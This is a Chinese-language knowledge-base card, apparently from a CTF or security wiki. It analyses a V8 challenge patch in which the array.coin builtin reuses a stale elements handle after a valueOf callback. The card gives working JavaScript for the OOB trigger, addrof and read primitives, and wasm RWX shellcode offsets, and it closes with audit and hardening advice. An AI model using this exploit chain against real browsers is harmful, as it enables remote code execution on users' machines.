---
id: binary-pwn-browser-v8-arraycoin-tonumber-callback-stale-elements-oob-wasm
title: V8 自定义 builtin array.coin 的 ToNumber 回调副作用 UAF：elements 句柄过期后写 37 号槽，相邻分配占位得 OOB 数组接 wasm RCE
type: scenario
domain: binary
path: binary/pwn/browser
technique: v8-arraycoin-tonumber-side-effect-stale-elements-oob-wasm
tags:
- v8
- browser
- pwn
- uaf
- oob
- wasm
- javascript
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1253
  verified_at: '2026-12-14T14:39:59+08:00'
  notes: 已对照原文核对；ArrayCoin patch、ToNumber 回调改 length 致 elements 句柄过期、连续分配占位得 OOB、0x2f/0x4c 偏移、wasm 链与弹计算器均与截图一致；首次 GC 喷内存方案不稳定按原文说明；原文未标 V8 版本
url: /docs/binary/pwn/browser/binary-pwn-browser-v8-arraycoin-tonumber-callback-stale-elements-oob-wasm/
draft: false
kb_aliases:
- ArrayCoin UAF
- array.coin 漏洞
- ToNumber 回调副作用
- elements 缓存过期
- V8 连续分配 OOB 数组
- 浏览器题 patch 分析
---

## 一句话结论

题目 patch 给 V8 注册了 `array.coin(length, value)` builtin：它先把 `array->elements()` 取成局部 `FixedDoubleArray` 句柄，随后调用 `Object::ToNumber(value)`——该调用可经 `valueOf` 执行任意 JS，回调里修改 `array.length` 会触发 elements 重新分配/GC，返回后代码仍用旧句柄 `elements.set(37, value)` 写入已失效或被复用的内存（UAF write）；利用时在 `valueOf` 里按 V8 连续分配布局创建新数组占住旧 elements 之后的位置，让 37 号槽的写入落到新数组的 length 字段，得到 OOB 数组，再走 addrof/任意读写/wasm RWX 页执行 shellcode。

## 原理

- **Patch 结构**：`BUILTIN(ArrayCoin)` 要求 3 个参数，`Object::ToObject(receiver)` 后强转 `JSArray`，然后 `FixedDoubleArray elements = FixedDoubleArray::cast(array->elements());` 把 elements 存进局部变量；接着对 `args[1]`、`args[2]` 各做一次 `Object::ToNumber`，最后 `if (37 < array_length) elements.set(37, value->Number())`。
- **副作用点**：`Object::ToNumber` 对对象参数会调用其 `valueOf`/`toString`，即用户 JS 在 builtin 执行中途被回调。回调里 `array.length = 0x100` 会让 V8 为扩容重新分配 elements（旧 `FixedDoubleArray` 被替换/可回收），而 builtin 持有的仍是旧句柄——`elements.set(37, ...)` 成为对已释放/被复用对象的写。
- **检查顺序错误**：`37 < array_length` 的 `array_length` 在两次 ToNumber 之后才读取，所以初始 `array.length` 可以小于 37（原文 34），在 `valueOf` 里再把 length 改大即可绕过检查，同时完成扩容。
- **为什么能稳定 OOB**：V8 的堆分配在年轻代是连续的（bump-pointer）。回调中按顺序 `victim = new Array(12)` → `array.length = 0x100` → `float_victim = new Array(0x10)`，新分配的 elements/对象会紧挨着旧数组的地址空间；旧句柄的 `set(37, value)` 恰好写到后一个数组对象的 length 字段，把 length 改成超大值（原文 int victim 长度变为 320471036，float victim 变为 65536），得到 OOB 数组。
- **第一次尝试为何不可靠**：纯 GC 喷内存（先 `new Array(100)` 一批再 `new Array(37)` 占位）依赖跨页精确占位；V8 GC 不像 glibc 有 tcache 式缓存，且每加一句 JS 代码都会改变内存布局，复现率接近 0；第二次利用“连续分配 + 只分配两次数组”的思路才稳定。
- **后续利用链**：OOB float 数组 → 用固定标记值（如 `1111222233334444` 的 double 位型、0x41 长度）扫描定位 `vicobj.obj` 指针槽与 `ArrayBuffer` backing store 指针槽 → `addrof`（把对象赋给 `vicobj.obj` 后读指针）与任意地址读写（覆写 backing store 指针）→ 顺 wasm 导出函数链 `SharedFunctionInfo → WasmExportedFunctionData → Instance → RWX 代码页`，把 shellcode 写入该页并调用导出函数执行（原文最终弹出计算器）。

## 触发条件

- 目标 d8/V8 打了含 `ArrayCoin` 自定义 builtin 的 patch（题目提供 patch/diff），release build（patch 注释明确 debug build 不可利用）。
- 能执行任意 JS（d8 或浏览器），无 V8 sandbox / wasm 代码页保护等后续缓解。
- builtin 在回调前缓存对象内部指针（elements）且回调后继续使用；长度检查在回调之后读取。

## 利用步骤

1. 读 patch：确认 builtin 中 `elements` 句柄的获取时机与 `ToNumber` 调用顺序，找出“回调后可修改的状态”。
2. 构造 `length`/`value` 两个带 `valueOf` 的对象；`value` 的 `valueOf` 里做堆布局：`victim = new Array(12)` → `array.length = 0x100`（触发扩容）→ `float_victim = new Array(0x10)`。
3. 初始 `array.length = 34`（<37），调用 `array.coin(length, value)`，回调后检查被绕过，旧 elements 的第 37 槽写入相邻新数组的 length 字段。
4. 验证 `victim.length`/`float_victim.length` 变成巨大值，得到 OOB 数组。
5. 用标记值扫描 OOB 数组定位目标对象与 ArrayBuffer backing store 指针偏移，建立 `addrof` 与任意读写原语。
6. 解析 wasm 导出函数对象链找到 RWX 页，写入 shellcode，调用导出函数执行；验证命令执行/弹计算器。

## PoC

OOB 触发（原文第二次尝试的核心）：

```javascript
var val = {
    valueOf: function () {
        victim = new Array(12);
        array.length = 0x100;          // 扩容，旧 elements 句柄失效
        float_victim = new Array(0x10);
        float_victim[0] = 1.1;
        return 999999999999999;
    }
};
let array = [];
array.length = 34;                     // <37，检查在回调后才读取
array.coin({valueOf: () => 20000000000000}, val);
console.log(victim.length);            // 被写成超大值
victim[273] = 0x10000;                 // 相邻覆盖 float 数组 length
console.log(float_victim.length);      // 65536，OOB 数组
```

后续原语（原文 exploit 关键步骤）：

```javascript
// 扫描 OOB 数组定位 vicobj.obj 指针槽与 ArrayBuffer backing store 指针槽
function addrof(obj) { vicobj.obj = obj; return Int64.fromDouble(float_victim[obj_off]); }
function read8(addr) { float_victim[buf_off] = addr.asDouble(); return Int64.fromDouble(new Float64Array(victimbuffer, 0, 8)[0]); }
// wasm 导出函数 → SharedFunctionInfo(+0x18) → WasmExportedFunctionData(+0x8) → Instance(+0x10) → RWX 页(+0x80)
// 向 RWX 页写 shellcode 后调用导出函数
```

说明：原文完整 exploit 还包含 Int64/Struct 工具与标记扫描细节；上述偏移（0x18/0x8/0x10/0x80）来自原文对该版本 V8 的调试输出，需按目标版本核对。

## 变体与关联

- 通用 V8 OOB→任意读写→wasm RWX shellcode 链见 [[binary-pwn-browser-v8-oob-double-array-arraybuffer-backingstore-jit-rwx-shellcode]]、[[binary-pwn-browser-v8-oob-length-overwrite-bypass-elements-map-check-addrof-fakeobj]]；本卡的增量是漏洞成因（ToNumber 回调后使用过期 elements 句柄）与“连续分配占位”的稳定 OOB 构造。
- 同类“JS 回调/副作用破坏 JIT 或 builtin 假设”的 V8 漏洞见 [[binary-pwn-browser-v8-cve-2020-6418-jscall-pop-side-effect-type-confusion-wasm-rce]]、[[binary-pwn-browser-v8-cve-2018-17463-object-create-side-effect-checkmaps-type-confusion]]。
- 变体：任何在用户回调（valueOf/toString/getter）之后继续使用回调前缓存的对象内部指针的 builtin 都可能复现同类 UAF；把 OOB 对象换成 Float/Obj 数组可适配不同指针压缩配置。
- 边界：V8 开启指针压缩/sandbox、wasm 代码页只读（写保护）、或 patch 改为回调后重新获取 elements/在回调前完成长度检查时，本链失效。

## 检测与防御

- 代码审计：builtin/内联优化代码在调用可能执行 JS 的 API（ToNumber/ToObject/getter）后，必须重新读取对象状态（elements、length、map），不能复用回调前的句柄/假设。
- 加固：启用 V8 sandbox、wasm 写保护（W^X）、指针压缩与 CFI；及时跟进 V8 安全补丁。
- 检测：d8/浏览器进程出现大量 Array 分配后立即越界访问、wasm 代码页被写入、异常的 length 巨大值对象；CTF 环境中关注 patch 引入的自定义 builtin。
